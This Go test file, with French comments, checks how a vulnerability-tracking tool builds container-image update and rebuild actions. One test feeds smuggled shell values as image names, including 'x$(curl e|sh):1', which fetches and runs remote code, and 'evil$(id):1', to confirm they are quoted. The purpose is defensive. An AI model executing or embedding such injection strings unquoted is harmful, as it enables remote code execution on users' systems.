package store

import (
	"context"
	"slices"
	"strings"
	"testing"
)

// imagePlan : un conteneur, une faille corrigeable dans son image, la dernière version connue
// (toutes séries confondues) et les vérifications des versions données.
func imagePlan(t *testing.T, image, digest, latest string, verified []LatestVersion) ActionPlan {
	t.Helper()
	ctx := context.Background()
	st := openTest(t)
	must(t, st.ReplacePackages(ctx, "image:x", []Pkg{{Ecosystem: "Debian:12", Name: "openssl", Version: "3.0.1", Location: "var/lib/dpkg/status"}}, ""))
	must(t, st.SyncTargets(ctx, "vps1", []Target{{ID: "vps1/container:x", Kind: "container", Name: "x", Image: image, ImageDigest: digest, Source: "image:x"}}, ""))
	must(t, st.UpsertVuln(ctx, Vuln{ID: "DEBIAN-1", Severity: "HIGH", Score: 7.5}))
	must(t, st.SetPackageVulns(ctx, PkgKey{"Debian:12", "openssl", "3.0.1"}, []PkgVuln{{VulnID: "DEBIAN-1", Fixed: "3.0.2"}}))
	if latest != "" {
		name, tag := imageName(image)
		must(t, st.ReplaceBumps(ctx, "conteneurs", []Bump{{
			ID: "|conteneur|image|" + name + "|", Scope: "conteneurs", File: "conteneur", Kind: "image", Name: name, Current: tag, Latest: latest, Floating: IsFloatingTag(tag),
		}}))
	}
	must(t, st.ReplaceLatestVersions(ctx, "conteneurs", verified))
	plan, err := st.Actions(ctx, "", "")
	must(t, err)
	return plan
}

func onlyImage(t *testing.T, plan ActionPlan) Action {
	t.Helper()
	if len(plan.Actions) != 1 || plan.Actions[0].Kind != ActImage {
		t.Fatalf("une action d'image attendue : %+v", plan.Actions)
	}
	return plan.Actions[0]
}

// elasticsearch 7.17.27 : la dernière version est 9.6.0, mais le geste d'un soir reste dans la
// série 7.17 ; la dernière série est dite en une phrase.
func TestImageUpdateStaysInSeries(t *testing.T) {
	a := onlyImage(t, imagePlan(t, "elasticsearch:7.17.27", "", "9.6.0",
		[]LatestVersion{{Kind: "image", Name: "elasticsearch", Current: "7.17.27", Latest: "9.6.0", Series: "7.17.29"}}))
	if a.To != "7.17.29" || a.NextSeries != "9.6.0" || a.Series != "7.17" || a.SeriesChange || a.VersionCheck != CheckNewer {
		t.Errorf("action : %+v", a)
	}
	if s := joined(a); !strings.Contains(s, "7.17.29 (vous avez 7.17.27)") || !strings.Contains(s, "dernière série : 9.6.0") {
		t.Errorf("étapes : %s", s)
	}
	if len(a.Notes) != 1 || a.Notes[0] != noteUpTo || !slices.Contains(a.Steps, noteUpTo) {
		t.Errorf("la remarque générale reste dans les étapes et est marquée : %q", a.Notes)
	}
}

// La variante (-alpine) est gardée, la série d'un tag à deux nombres est sa majeure.
func TestImageUpdateKeepsVariantInSeries(t *testing.T) {
	a := onlyImage(t, imagePlan(t, "postgres:18.6-alpine", "", "19.0-alpine",
		[]LatestVersion{{Kind: "image", Name: "postgres", Current: "18.6-alpine", Latest: "19.0-alpine", Series: "18.7-alpine"}}))
	if a.To != "18.7-alpine" || a.NextSeries != "19.0-alpine" || a.SeriesChange {
		t.Errorf("action : %+v", a)
	}
}

// Série à jour, la suite est une autre majeure : le geste reste (des failles sont corrigées plus
// loin), mais il se prépare à part : pas de version proposée, pas de commande.
func TestImageSeriesUpToDateIsASeriesChange(t *testing.T) {
	a := onlyImage(t, imagePlan(t, "elasticsearch:7.17.27", "", "9.6.0",
		[]LatestVersion{{Kind: "image", Name: "elasticsearch", Current: "7.17.27", Latest: "9.6.0", Series: "7.17.27"}}))
	if a.To != "" || !a.SeriesChange || a.NextSeries != "9.6.0" || a.VersionCheck != CheckNewer || a.Command != "" {
		t.Errorf("action : %+v", a)
	}
	if !strings.HasPrefix(a.Title, "Préparer le changement de série de l'image elasticsearch") {
		t.Errorf("titre : %q", a.Title)
	}
	if s := joined(a); !strings.Contains(s, "Série 7.17 à jour ; la suite est en 9.6.0, montée majeure") || strings.Contains(s, "Une version plus récente existe") {
		t.Errorf("étapes : %s", s)
	}
}

// Série pas encore vérifiée (collecteur d'avant cette version) : rien n'est proposé hors série.
func TestImageSeriesUnknownProposesNoLeap(t *testing.T) {
	a := onlyImage(t, imagePlan(t, "n8nio/n8n:2.45.2", "", "3.7.4",
		[]LatestVersion{{Kind: "image", Name: "n8nio/n8n", Current: "2.45.2", Latest: "3.7.4"}}))
	if a.To != "" || !a.SeriesChange || a.NextSeries != "3.7.4" {
		t.Errorf("action : %+v", a)
	}
	if s := joined(a); !strings.Contains(s, "ne sait pas encore") || strings.Contains(s, "Une version plus récente existe") {
		t.Errorf("étapes : %s", s)
	}
}

// Une montée dans la même série reste la montée habituelle, sans mention de série.
func TestImageUpdateWithinSeriesUnchanged(t *testing.T) {
	a := onlyImage(t, imagePlan(t, "temporalio/auto-setup:1.28.1", "", "1.28.4",
		[]LatestVersion{{Kind: "image", Name: "temporalio/auto-setup", Current: "1.28.1", Latest: "1.28.4", Series: "1.28.4"}}))
	if a.To != "1.28.4" || a.NextSeries != "" || a.SeriesChange {
		t.Errorf("action : %+v", a)
	}
}

// mariadb:11 suit sa série : il se compare par condensat comme latest. À jour, le geste disparaît ;
// en retard, c'est « retélécharger », et la série 13 n'est qu'une information.
func TestMajorOnlyTagFloatsInItsSeries(t *testing.T) {
	cur := FloatingRef("11", "sha256:aaa")
	plan := imagePlan(t, "mariadb:11", "sha256:aaa", "13", []LatestVersion{
		{Kind: "image", Name: "mariadb", Current: "11", Latest: "13", Series: "11"},
		{Kind: "image", Name: "mariadb", Current: cur, Latest: cur},
	})
	if len(plan.Actions) != 0 || plan.Waiting != 1 {
		t.Errorf("mariadb:11 déjà retéléchargé : aucun geste attendu : %+v", plan)
	}
	a := onlyImage(t, imagePlan(t, "mariadb:11", "sha256:aaa", "13", []LatestVersion{
		{Kind: "image", Name: "mariadb", Current: cur, Latest: FloatingStale("11")},
	}))
	if !a.Floating || a.To != "" || a.VersionCheck != CheckNewer || a.NextSeries != "13" || a.Title != "Retélécharger l'image mariadb:11" {
		t.Errorf("action : %+v", a)
	}
	if s := joined(a); strings.Contains(s, "vous avez 11") || !strings.Contains(s, "Dernière série : 13") {
		t.Errorf("étapes : %s", s)
	}
}

// Un tag de variante sans numéro est flottant : jamais « vous avez s6 ».
func TestVariantTagsAreFloating(t *testing.T) {
	for _, tag := range []string{"s6", "alpine", "stable", "lts", "edge", "main", "feature-x"} {
		cur := FloatingRef(tag, "sha256:aaa")
		a := onlyImage(t, imagePlan(t, "filebrowser/filebrowser:"+tag, "sha256:aaa", "v2.63.23", []LatestVersion{
			{Kind: "image", Name: "filebrowser/filebrowser", Current: cur, Latest: FloatingStale(tag)},
		}))
		if !a.Floating || a.To != "" || a.Numbered != "v2.63.23" || a.Title != "Retélécharger l'image filebrowser/filebrowser:"+tag {
			t.Errorf("%s : %+v", tag, a)
		}
		if s := joined(a); strings.Contains(s, "vous avez") || strings.Contains(s, "Une version plus récente existe") {
			t.Errorf("%s : %s", tag, s)
		}
	}
}

// Une image que son registre ne connaît pas, sans hôte ni condensat : construite sur la machine.
func TestLocalImageAsksToRebuild(t *testing.T) {
	a := onlyImage(t, imagePlan(t, "postiz-custom:local", "", "",
		[]LatestVersion{{Kind: "image", Name: "postiz-custom", Current: "local", Latest: NotPublished}}))
	if !a.LocalBuild || a.Floating || a.To != "" || a.Title != "Reconstruire l'image locale postiz-custom:local" {
		t.Errorf("action : %+v", a)
	}
	if s := joined(a); !strings.Contains(s, "construite localement") || strings.Contains(s, "version plus récente existe") || strings.Contains(s, "n'a pas pu vérifier") {
		t.Errorf("étapes : %s", s)
	}
	if a.Command != "docker build --pull --no-cache -t postiz-custom:local ." {
		t.Errorf("commande : %q", a.Command)
	}
	// Une image Docker Hub pas encore vérifiée (ou d'un secondaire sans condensat) n'est pas locale.
	b := onlyImage(t, imagePlan(t, "nginx:1.27.0", "", "", nil))
	if b.LocalBuild {
		t.Errorf("nginx : %+v", b)
	}
}

// postiz-custom:local est construite sur place par postiz-builder (dépôt git) et utilisée par le service
// postiz, sans dépôt : ses failles sont à vous et vont au geste de reconstruction du dépôt, où le
// service s'ajoute.
func TestImageBuiltNextDoorJoinsTheRepoRebuild(t *testing.T) {
	ctx := context.Background()
	st := openTest(t)
	must(t, st.ReplacePackages(ctx, "image:postiz", []Pkg{{Ecosystem: "Debian:12", Name: "openssl", Version: "3.0.1", Location: "var/lib/dpkg/status"}}, ""))
	must(t, st.SyncTargets(ctx, "vps1", []Target{
		{
			ID: "vps1/container:builder", Kind: "container", Name: "postiz-image", Image: "postiz-custom:local", Source: "image:postiz",
			CoolifyName: "postiz-builder", CoolifyProject: "Alice", CoolifyGit: "alice/postiz custom",
		},
		{
			ID: "vps1/container:postiz", Kind: "container", Name: "postiz-up3c", Image: "postiz-custom:local", Source: "image:postiz",
			CoolifyName: "postiz", CoolifyProject: "Alice",
		},
		{
			ID: "vps1/container:other", Kind: "container", Name: "other", Image: "postiz-custom:local", Source: "image:postiz",
			ImageDigest: "sha256:pub",
		}, // même nom, mais tirée d'un registre : pas la même image
	}, ""))
	must(t, st.UpsertVuln(ctx, Vuln{ID: "DEBIAN-1", Severity: "HIGH", Score: 7.5}))
	must(t, st.SetPackageVulns(ctx, PkgKey{"Debian:12", "openssl", "3.0.1"}, []PkgVuln{{VulnID: "DEBIAN-1", Fixed: "3.0.2"}}))
	fs, err := st.Findings(ctx, FindingFilter{})
	must(t, err)
	for _, f := range fs {
		switch f.TargetID {
		case "vps1/container:postiz":
			if f.Origin != OriginOwn || f.BuiltFrom == "" {
				t.Errorf("le service utilise une image construite par vous : %+v", f.FindingTarget)
			}
		case "vps1/container:other":
			if f.Origin != OriginUsed {
				t.Errorf("image tirée d'un registre : %+v", f.FindingTarget)
			}
		}
	}
	plan, err := st.Actions(ctx, "", "")
	must(t, err)
	var rebuild *Action
	for i := range plan.Actions {
		a := &plan.Actions[i]
		if a.Kind == ActRebuild {
			rebuild = a
		}
		if a.Kind == ActImage && strings.Contains(a.Title, "postiz-custom") && len(a.Targets) == 1 && a.Targets[0].ID != "vps1/container:other" {
			t.Errorf("le service ne doit pas avoir son propre geste d'image : %+v", a)
		}
	}
	if rebuild == nil || len(rebuild.Targets) != 2 {
		t.Fatalf("un geste de reconstruction du dépôt, avec le builder et le service : %+v", plan.Actions)
	}
	if s := joined(*rebuild); !strings.Contains(s, "utilisée aussi par postiz") {
		t.Errorf("étapes : %s", s)
	}
}

// Les noms venus des cibles sont protégés dans les commandes à copier : jamais d'expansion du shell.
func TestCommandsQuoteTargetNames(t *testing.T) {
	for in, want := range map[string]string{
		"postiz-custom:local":  "postiz-custom:local",
		"ghcr.io/x/y:1@sha256": "ghcr.io/x/y:1@sha256",
		"x$(curl e|sh):1":      `'x$(curl e|sh):1'`,
		"it's":                 `'it'\''s'`,
		"-rf":                  "'-rf'",
		"":                     "''",
	} {
		if got := shellRef(in); got != want {
			t.Errorf("%q : %q, attendu %q", in, got, want)
		}
	}
	a := onlyImage(t, imagePlan(t, "evil$(id):1", "", "",
		[]LatestVersion{{Kind: "image", Name: "evil$(id)", Current: "1", Latest: NotPublished}}))
	if a.Command != "docker build --pull --no-cache -t 'evil$(id):1' ." {
		t.Errorf("commande : %q", a.Command)
	}
}

// Une application issue d'un dépôt que l'utilisateur a réglée sur « utilisé tel quel » ne
// transmet pas son dépôt aux cibles qui utilisent son image.
func TestBuilderSetAsUsedPassesNothing(t *testing.T) {
	ctx := context.Background()
	st := openTest(t)
	must(t, st.ReplacePackages(ctx, "image:postiz", []Pkg{{Ecosystem: "Debian:12", Name: "openssl", Version: "3.0.1", Location: "var/lib/dpkg/status"}}, ""))
	must(t, st.SyncTargets(ctx, "vps1", []Target{
		{ID: "vps1/container:builder", Kind: "container", Name: "b", Image: "postiz-custom:local", Source: "image:postiz", CoolifyGit: "alice/postiz custom"},
		{ID: "vps1/container:postiz", Kind: "container", Name: "postiz", Image: "postiz-custom:local", Source: "image:postiz"},
	}, ""))
	must(t, st.UpsertVuln(ctx, Vuln{ID: "DEBIAN-1", Severity: "HIGH", Score: 7.5}))
	must(t, st.SetPackageVulns(ctx, PkgKey{"Debian:12", "openssl", "3.0.1"}, []PkgVuln{{VulnID: "DEBIAN-1", Fixed: "3.0.2"}}))
	must(t, st.SetOrigin(ctx, "vps1/container:builder", OriginUsed))
	fs, err := st.Findings(ctx, FindingFilter{})
	must(t, err)
	for _, f := range fs {
		if f.TargetID == "vps1/container:postiz" && (f.Origin != OriginUsed || f.BuiltFrom != "") {
			t.Errorf("le réglage de l'utilisateur doit primer : %+v", f.FindingTarget)
		}
	}
}

// Dépendances indirectes sans dépendance directe connue : la remarque générale peut partir en tête
// de page, la consigne qui reste ne commence pas par « Sinon ».
func TestIndirectDepsStepsStandAlone(t *testing.T) {
	a := &Action{Kind: ActDeps, Ecosystem: ecoNpm}
	steps, _ := howTo(a, &actAcc{managers: map[string]bool{}, manifest: true}, nil)
	for _, st := range steps {
		if strings.HasPrefix(st, "Sinon") {
			t.Errorf("étape sans antécédent : %q", st)
		}
	}
	a.Via = []string{"express"}
	steps, _ = howTo(a, &actAcc{managers: map[string]bool{}, manifest: true}, nil)
	if !slices.Contains(steps, "Sinon, rafraîchir le lockfile dans les limites des versions déclarées.") {
		t.Errorf("avec Via : %q", steps)
	}
}
